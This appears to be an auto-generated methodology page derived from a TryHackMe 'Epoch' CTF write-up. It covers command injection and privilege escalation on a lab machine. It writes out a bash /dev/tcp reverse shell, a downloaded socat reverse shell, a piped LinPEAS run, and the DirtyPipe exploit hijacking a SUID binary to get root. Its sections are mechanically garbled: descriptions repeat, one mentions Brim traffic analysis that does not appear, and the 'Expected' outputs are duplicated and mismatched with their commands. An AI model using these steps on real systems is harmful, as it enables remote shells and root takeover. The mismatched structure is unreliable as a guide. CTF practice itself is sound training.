# Epoch

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4D149C9EA4CDF99`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Epoch/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Epoch/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Epoch room, you'll learn: Inspecting malicious traffics in Brim and more! Without further ado, let's dive in. Overall difficulty for me: Very easy

## Concept

Welcome to my another writeup! In this TryHackMe Epoch room, you'll learn: Inspecting malicious traffics in Brim and more! Without further ado, let's dive in. Overall difficulty for me: Very easy

## Objective

Reproduce the documented solution for Epoch and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Foothold
- Initial Foothold (command 2)
- Privilege Escalation (Optional)
- Privilege Escalation (Optional) (command 2)

## Tools

curl, wget, netcat, socat, python, file

## Phases

### exploitation: Initial Foothold

In here, you can type env to get the flag. Or get a reverse shell! Reverse shell: Payload: (Generated from revshells.com) Setup a nc listener: Send the payload: Flag:

```bash
/bin/bash -i >& /dev/tcp/{target_ip}/443 0>&1
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# nc -lnvp 443 
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# nc -lnvp 443 
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 55158
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
challenge@e7c1352e71ec:~$ whoami;hostname;id
whoami;hostname;id;ip a
challenge
e7c1352e71ec
uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)

### exploitation: Initial Foothold (command 2)

In here, you can type env to get the flag. Or get a reverse shell! Reverse shell: Payload: (Generated from revshells.com) Setup a nc listener: Send the payload: Flag:

Documented artifact:
challenge@e7c1352e71ec:~$ env
HOSTNAME=e7c1352e71ec
PWD=<REDACTED_SECRET>
HOME=/home/challenge
LS_COLORS=
GOLANG_VERSION=1.15.7
FLAG=<REDACTED_FLAG>
SHLVL=2
PATH=/usr/local/go/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
_=/usr/bin/env

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# nc -lnvp 443 
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# nc -lnvp 443 
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 55158
bash: cannot set terminal process group (1): Inappropriate ioctl for device
bash: no job control in this shell
challenge@e7c1352e71ec:~$ whoami;hostname;id
whoami;hostname;id;ip a
challenge
e7c1352e71ec
uid=1000(challenge) gid=1000(challenge) groups=1000(challenge)

### privilege_escalation: Privilege Escalation (Optional)

Stable shell via socat: LinPEAS: Hmm... Let's try the DirtyPipe kernel exploit: Confirm the target machine has gcc installed: It's has gcc, so we can compile the C exploit in there. Compile the C exploit: In this kernel exploit, it needs a SUID sticky bit binary! Let's use the /usr/bin/chfn as the binary that we want to hijack: I'm root! :D

Documented artifact:
┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64]
└─# python3 -m http.server 80           
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

challenge@e7c1352e71ec:~$ wget http://{target_ip}/socat -O /tmp/socat;chmod +x /tmp/socat;/tmp/socat TCP:{target_ip}:4444 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane

┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4444
2022/11/01 23:57:17 socat[14829] N opening character device "/dev/pts/2" for reading and writing
2022/11/01 23:57:17 socat[14829] N listening on AF=2 0.0.0.0:4444
                                                                 2022/11/01 23:57:19 socat[14829] N accepting connection from AF=2 {target_ip}:54494 on AF=2 {target_ip}:4444
                                                                  2022/11/01 23:57:19 socat[14829] N starting data transfer loop with FDs [5,5] and [7,7]
                                              challenge@e7c1352e71ec:~$ 
challenge@e7c1352e71ec:~$ stty rows 23 columns 107
challenge@e7c1352e71ec:~$ export TERM=xterm-256color
challenge@e7c1352e71ec:~$ ^C
challenge@e7c1

**Expected:** ┌──(root🌸siunam)-[/opt/PEAS]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

challenge@e7c1352e71ec:~$ curl -s http://{target_ip}/linpeas.sh | bash
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-3560

Vulnerable to CVE-2022-0847
[...]
╔══════════╣ Executing Linux Exploit Suggester
╚ https://github.com/mzet-/linux-exploit-suggester
[+] [CVE-2022-0847] DirtyPipe

   Details: https://dirtypipe.cm4all.com/
   Exposure: probable
   Tags: [ ubuntu=(20.04|21.04) ],debian=11
   Download URL: https://haxx.in/files/dirtypipez.c

[+] [CVE-2021-22555] Netfilter heap out-of-bounds write

   Details: https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
   Exposure: probable
   Tags: [ ubuntu=20.04 ]{kernel:5.8.0-*}
   Download URL: https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c
   ext-url: https://raw.githubusercontent.com/bcoles/kernel-exploits/master/CVE-2021-22555/explo
...
challenge@e7c1352e71ec:/tmp$ which gcc
/usr/bin/gcc
...
challenge@e7c1352e71ec:/tmp$ ./dirtypipez /usr/bin/chfn
[+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..

### privilege_escalation: Privilege Escalation (Optional) (command 2)

Stable shell via socat: LinPEAS: Hmm... Let's try the DirtyPipe kernel exploit: Confirm the target machine has gcc installed: It's has gcc, so we can compile the C exploit in there. Compile the C exploit: In this kernel exploit, it needs a SUID sticky bit binary! Let's use the /usr/bin/chfn as the binary that we want to hijack: I'm root! :D

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Epoch]
└─# wget https://haxx.in/files/dirtypipez.c

challenge@e7c1352e71ec:~$ wget http://{target_ip}/dirtypipez.c -O /tmp/dirtypipez.c;cd /tmp

**Expected:** ┌──(root🌸siunam)-[/opt/PEAS]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

challenge@e7c1352e71ec:~$ curl -s http://{target_ip}/linpeas.sh | bash
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-3560

Vulnerable to CVE-2022-0847
[...]
╔══════════╣ Executing Linux Exploit Suggester
╚ https://github.com/mzet-/linux-exploit-suggester
[+] [CVE-2022-0847] DirtyPipe

   Details: https://dirtypipe.cm4all.com/
   Exposure: probable
   Tags: [ ubuntu=(20.04|21.04) ],debian=11
   Download URL: https://haxx.in/files/dirtypipez.c

[+] [CVE-2021-22555] Netfilter heap out-of-bounds write

   Details: https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
   Exposure: probable
   Tags: [ ubuntu=20.04 ]{kernel:5.8.0-*}
   Download URL: https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c
   ext-url: https://raw.githubusercontent.com/bcoles/kernel-exploits/master/CVE-2021-22555/explo
...
challenge@e7c1352e71ec:/tmp$ which gcc
/usr/bin/gcc
...
challenge@e7c1352e71ec:/tmp$ ./dirtypipez /usr/bin/chfn
[+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..

### privilege_escalation: Privilege Escalation (Optional) (command 3)

Stable shell via socat: LinPEAS: Hmm... Let's try the DirtyPipe kernel exploit: Confirm the target machine has gcc installed: It's has gcc, so we can compile the C exploit in there. Compile the C exploit: In this kernel exploit, it needs a SUID sticky bit binary! Let's use the /usr/bin/chfn as the binary that we want to hijack: I'm root! :D

Documented artifact:
challenge@e7c1352e71ec:/tmp$ gcc dirtypipez.c -o dirtypipez

challenge@e7c1352e71ec:/tmp$ ./dirtypipez 
Usage: ./dirtypipez SUID

**Expected:** ┌──(root🌸siunam)-[/opt/PEAS]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

challenge@e7c1352e71ec:~$ curl -s http://{target_ip}/linpeas.sh | bash
[...]
╔══════════╣ CVEs Check
Vulnerable to CVE-2021-3560

Vulnerable to CVE-2022-0847
[...]
╔══════════╣ Executing Linux Exploit Suggester
╚ https://github.com/mzet-/linux-exploit-suggester
[+] [CVE-2022-0847] DirtyPipe

   Details: https://dirtypipe.cm4all.com/
   Exposure: probable
   Tags: [ ubuntu=(20.04|21.04) ],debian=11
   Download URL: https://haxx.in/files/dirtypipez.c

[+] [CVE-2021-22555] Netfilter heap out-of-bounds write

   Details: https://google.github.io/security-research/pocs/linux/cve-2021-22555/writeup.html
   Exposure: probable
   Tags: [ ubuntu=20.04 ]{kernel:5.8.0-*}
   Download URL: https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c
   ext-url: https://raw.githubusercontent.com/bcoles/kernel-exploits/master/CVE-2021-22555/explo
...
challenge@e7c1352e71ec:/tmp$ which gcc
/usr/bin/gcc
...
challenge@e7c1352e71ec:/tmp$ ./dirtypipez /usr/bin/chfn
[+] hijacking suid binary..
[+] dropping suid shell..
[+] restoring suid binary..

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Epoch/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Epoch/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
